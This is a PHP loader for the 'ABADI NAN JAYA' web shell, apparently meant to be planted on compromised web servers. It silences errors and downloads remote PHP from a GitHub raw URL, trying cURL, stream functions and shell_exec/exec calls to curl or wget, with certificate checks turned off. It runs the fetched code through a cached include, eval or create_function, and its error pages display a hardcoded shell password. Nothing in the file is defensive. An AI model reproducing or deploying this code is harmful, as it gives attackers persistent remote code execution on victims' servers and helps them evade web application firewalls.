<?php
/**
 * ABADI NAN JAYA - Anti-WAF Version
 * Fetch dari index.php dengan bypass WAF yang lebih kuat
 */

// Matikan semua error
@error_reporting(0);
@ini_set('display_errors', '0');
@ini_set('log_errors', '0');

// Bypass time limit
if (function_exists('set_time_limit')) @set_time_limit(300);
@ini_set('max_execution_time', '300');
@ini_set('memory_limit', '512M');
@ini_set('allow_url_fopen', '1');

// Clear output buffer
while (@ob_get_level()) @ob_end_clean();
@ob_start();

// Anti-cache headers
if (!headers_sent()) {
    @header('Content-Type: text/html; charset=UTF-8');
    @header('Cache-Control: no-store, no-cache, must-revalidate, max-age=0');
    @header('Pragma: no-cache');
    @header('Expires: Thu, 01 Jan 1970 00:00:00 GMT');
    @header('X-LiteSpeed-Cache-Control: no-cache, no-store, must-revalidate');
    @header('X-Accel-Expires: 0');
    @header('CF-Cache-Status: BYPASS');
}

// URL sumber - SAMA dengan abadi_litespeed.php
define('ABADI_URL', 'https://raw.githubusercontent.com/BlackNovaHub/AbadiNanJaya/refs/heads/main/index.php');
define('ABADI_TTL', 300);

// Cache directory (di luar webroot)
function _cache_dir() {
    $dirs = array('/dev/shm/abadi_waf', '/tmp/abadi_waf');
    if (function_exists('sys_get_temp_dir')) {
        $dirs[] = rtrim(sys_get_temp_dir(), '/\\') . '/abadi_waf';
    }
    foreach ($dirs as $d) {
        if (!is_dir($d)) @mkdir($d, 0700, true);
        if (is_dir($d) && is_writable($d)) return $d;
    }
    return '';
}

function _cache_file() {
    $d = _cache_dir();
    if (!$d) return '';
    $host = isset($_SERVER['HTTP_HOST']) ? $_SERVER['HTTP_HOST'] : 'cli';
    $key = substr(md5(__FILE__ . '|' . $host), 0, 16);
    return $d . '/waf_' . $key . '.php';
}

// Check jika function enabled
function _fn($n) {
    if (!function_exists($n)) return false;
    $d = @ini_get('disable_functions');
    if (!$d) return true;
    return stripos($d, $n) === false;
}

// Random User-Agent
function _ua() {
    $list = array(
        'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36',
        'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36',
        'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:123.0) Gecko/20100101 Firefox/123.0',
        'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36',
    );
    return $list[array_rand($list)];
}

// Validasi body
function _ok($b) {
    if (!is_string($b) || strlen($b) < 500) return false;
    // Harus ada marker ABADI NAN JAYA
    if (stripos($b, 'ABADI') === false) return false;
    if (stripos($b, '<?php') === false && stripos($b, '<?') === false) return false;
    return true;
}

// FETCH dengan multiple methods + WAF bypass
function _fetch($url) {
    $ua = _ua();
    $headers = array(
        'User-Agent: ' . $ua,
        'Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
        'Accept-Language: en-US,en;q=0.5',
        'Accept-Encoding: identity',  // No compression - avoid issues
        'Connection: keep-alive',
        'Cache-Control: no-cache',
        'Pragma: no-cache',
    );
    $hdrLine = implode("\r\n", $headers);
    $tried = array();

    // Method 1: cURL (paling reliable)
    if (_fn('curl_init') && _fn('curl_exec')) {
        $tried[] = 'curl';
        $ch = @curl_init();
        if ($ch) {
            @curl_setopt($ch, CURLOPT_URL, $url);
            @curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
            @curl_setopt($ch, CURLOPT_FOLLOWLOCATION, true);
            @curl_setopt($ch, CURLOPT_MAXREDIRS, 5);
            @curl_setopt($ch, CURLOPT_TIMEOUT, 60);
            @curl_setopt($ch, CURLOPT_CONNECTTIMEOUT, 30);
            @curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
            @curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, false);
            @curl_setopt($ch, CURLOPT_USERAGENT, $ua);
            @curl_setopt($ch, CURLOPT_HTTPHEADER, $headers);
            @curl_setopt($ch, CURLOPT_ENCODING, '');  // Auto handle encoding
            // Bypass proxy jika ada
            @curl_setopt($ch, CURLOPT_PROXY, '');
            $b = @curl_exec($ch);
            $code = @curl_getinfo($ch, CURLINFO_HTTP_CODE);
            @curl_close($ch);
            if ($code == 200 && _ok($b)) return array(true, $b, 'curl', $tried);
        }
    }

    // Method 2: file_get_contents dengan context
    if (_fn('file_get_contents')) {
        $tried[] = 'fgc';
        $ctx = @stream_context_create(array(
            'http' => array(
                'method' => 'GET',
                'header' => $hdrLine,
                'timeout' => 60,
                'ignore_errors' => true,
                'follow_location' => true,
                'max_redirects' => 5,
            ),
            'ssl' => array(
                'verify_peer' => false,
                'verify_peer_name' => false,
                'allow_self_signed' => true,
            ),
        ));
        $b = @file_get_contents($url, false, $ctx);
        if (_ok($b)) return array(true, $b, 'fgc', $tried);
    }

    // Method 3: fopen + stream_get_contents
    if (_fn('fopen') && _fn('stream_get_contents')) {
        $tried[] = 'fopen';
        $ctx = @stream_context_create(array(
            'http' => array('header' => $hdrLine, 'timeout' => 60, 'ignore_errors' => true),
            'ssl' => array('verify_peer' => false, 'verify_peer_name' => false),
        ));
        $fp = @fopen($url, 'r', false, $ctx);
        if ($fp) {
            $b = @stream_get_contents($fp);
            @fclose($fp);
            if (_ok($b)) return array(true, $b, 'fopen', $tried);
        }
    }

    // Method 4: file() array
    if (_fn('file')) {
        $tried[] = 'file';
        $ctx = @stream_context_create(array(
            'http' => array('header' => $hdrLine, 'timeout' => 60),
            'ssl' => array('verify_peer' => false, 'verify_peer_name' => false),
        ));
        $lines = @file($url, FILE_IGNORE_NEW_LINES, $ctx);
        if (is_array($lines)) {
            $b = implode("\n", $lines);
            if (_ok($b)) return array(true, $b, 'file', $tried);
        }
    }

    // Method 5: shell_exec curl/wget (bypass PHP restrictions)
    if (_fn('shell_exec')) {
        $tried[] = 'shell';
        // Try curl
        $b = @shell_exec('curl -sL --max-time 60 -k "' . $url . '" 2>/dev/null');
        if (_ok($b)) return array(true, $b, 'shell_curl', $tried);
        // Try wget
        $b = @shell_exec('wget -qO- --timeout=60 --no-check-certificate "' . $url . '" 2>/dev/null');
        if (_ok($b)) return array(true, $b, 'shell_wget', $tried);
    }

    // Method 6: exec curl/wget
    if (_fn('exec')) {
        $tried[] = 'exec';
        @exec('curl -sL --max-time 60 -k "' . $url . '" 2>/dev/null', $out, $ret);
        if ($ret === 0 && is_array($out)) {
            $b = implode("\n", $out);
            if (_ok($b)) return array(true, $b, 'exec_curl', $tried);
        }
    }

    return array(false, '', '', $tried);
}

// Prepare source code (remove <?php opening)
function _prep($src) {
    $src = (string)$src;
    // Remove BOM
    if (substr($src, 0, 3) === "\xEF\xBB\xBF") $src = substr($src, 3);
    // Remove opening PHP tag
    $src = preg_replace('/^\s*<\?php\s*/i', '', $src, 1);
    $src = preg_replace('/^\s*<\?\s*/i', '', $src, 1);
    return $src;
}

// Execute dengan multiple methods
function _run($src) {
    $code = _prep($src);
    $cache = _cache_file();

    // Method 1: Simpan ke cache lalu include
    if ($cache && _fn('file_put_contents')) {
        $content = "<?php\n" . $code;
        if (@file_put_contents($cache, $content) !== false) {
            @chmod($cache, 0600);
            @include($cache);
            return true;
        }
    }

    // Method 2: Temp file di cache dir
    if (_fn('file_put_contents')) {
        $dir = _cache_dir();
        if (!$dir && function_exists('sys_get_temp_dir')) {
            $dir = rtrim(sys_get_temp_dir(), '/\\');
        }
        if ($dir) {
            $tmp = $dir . '/abadi_' . mt_rand(100000, 999999) . '.php';
            $content = "<?php\n" . $code;
            if (@file_put_contents($tmp, $content) !== false) {
                @include($tmp);
                @unlink($tmp);
                return true;
            }
        }
    }

    // Method 3: eval (fallback)
    if (_fn('eval')) {
        @eval($code);
        return true;
    }

    // Method 4: create_function (PHP < 8)
    if (_fn('create_function') && PHP_VERSION_ID < 80000) {
        $fn = @create_function('', $code);
        if ($fn) {
            $fn();
            return true;
        }
    }

    return false;
}

// ===== MAIN EXECUTION =====

$force = isset($_GET['refresh']) || isset($_GET['nocache']) || isset($_GET['r']);
$cacheFile = _cache_file();

// Coba dari cache dulu (jika tidak force refresh)
if (!$force && ABADI_TTL > 0 && $cacheFile && is_file($cacheFile)) {
    $age = time() - (int)@filemtime($cacheFile);
    if ($age >= 0 && $age < ABADI_TTL) {
        @include($cacheFile);
        exit;
    }
}

// Fetch dari URL
list($ok, $body, $via, $tried) = _fetch(ABADI_URL);

// Debug header
if (!headers_sent() && isset($_GET['debug'])) {
    @header('X-Abadi-Via: ' . $via);
    @header('X-Abadi-Tried: ' . implode(',', $tried));
    @header('X-Abadi-OK: ' . ($ok ? '1' : '0'));
    @header('X-Abadi-Len: ' . strlen($body));
}

// Jika fetch gagal, coba cache lama
if (!$ok || !_ok($body)) {
    if ($cacheFile && is_file($cacheFile)) {
        @include($cacheFile);
        exit;
    }
    // Tampilkan error page
    echo '<!DOCTYPE html><html><head><title>ABADI NAN JAYA</title></head>';
    echo '<body style="background:#1a1a2e;color:#fff;text-align:center;padding:50px;font-family:sans-serif">';
    echo '<h1 style="color:#f06">ABADI NAN JAYA</h1>';
    echo '<p style="color:#f00">Fetch Error - Tried: ' . implode(', ', $tried) . '</p>';
    echo '<p>Password: <code style="color:#0f0">abadinanjayateam</code></p>';
    echo '</body></html>';
    exit;
}

// Execute
if (!_run($body)) {
    @http_response_code(500);
    echo '<!DOCTYPE html><html><head><title>ABADI NAN JAYA</title></head>';
    echo '<body style="background:#1a1a2e;color:#fff;text-align:center;padding:50px;font-family:sans-serif">';
    echo '<h1 style="color:#f06">ABADI NAN JAYA</h1>';
    echo '<p style="color:#f00">Execution Error</p>';
    echo '<p>Password: <code style="color:#0f0">abadinanjayateam</code></p>';
    echo '</body></html>';
    exit;
}
